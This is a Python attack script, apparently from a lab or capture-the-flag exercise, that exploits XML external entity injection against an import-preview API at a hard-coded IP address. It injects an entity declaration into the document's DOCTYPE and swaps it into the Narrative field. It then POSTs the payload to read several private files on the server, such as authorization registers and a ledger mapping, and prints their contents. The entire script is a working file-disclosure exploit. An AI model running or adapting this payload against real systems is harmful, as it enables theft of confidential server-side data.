import urllib.request, urllib.error, time

B = 'http://89.108.127.99:8097'
doc = open('/tmp/mr/doc.xml', encoding='utf-8').read()
targets = ['file:///app/private/operations-register.xml', 'file:///app/private/historic-authorizations.xml',
           'file:///app/private/archive-replay.xml', 'file:///app/private/authorizations.xml',
           'file:///app/private/ledger-mapping.txt']
for uri in targets:
    xml = doc.replace('<m:Narrative>&footer;</m:Narrative>', '<m:Narrative>&x;</m:Narrative>').replace(
        '<!DOCTYPE m:ClearingEnvelope SYSTEM "file:///app/private/clearing.dtd">',
        '<!DOCTYPE m:ClearingEnvelope SYSTEM "file:///app/private/clearing.dtd" [<!ENTITY x SYSTEM "' + uri + '">]>')
    r = urllib.request.Request(B + '/api/imports/preview', data=xml.encode(),
                               headers={'Content-Type': 'application/xml'}, method='POST')
    try:
        with urllib.request.urlopen(r, timeout=20) as resp:
            body = resp.read().decode('utf-8', 'replace')
            print(f'== {uri} {resp.status} len={len(body)} ==', flush=True)
            print(body[:2500], flush=True)
    except urllib.error.HTTPError as e:
        print(f'== {uri} {e.code} ==', e.read().decode('utf-8', 'replace')[:200], flush=True)
    time.sleep(2.5)
print('DONE')
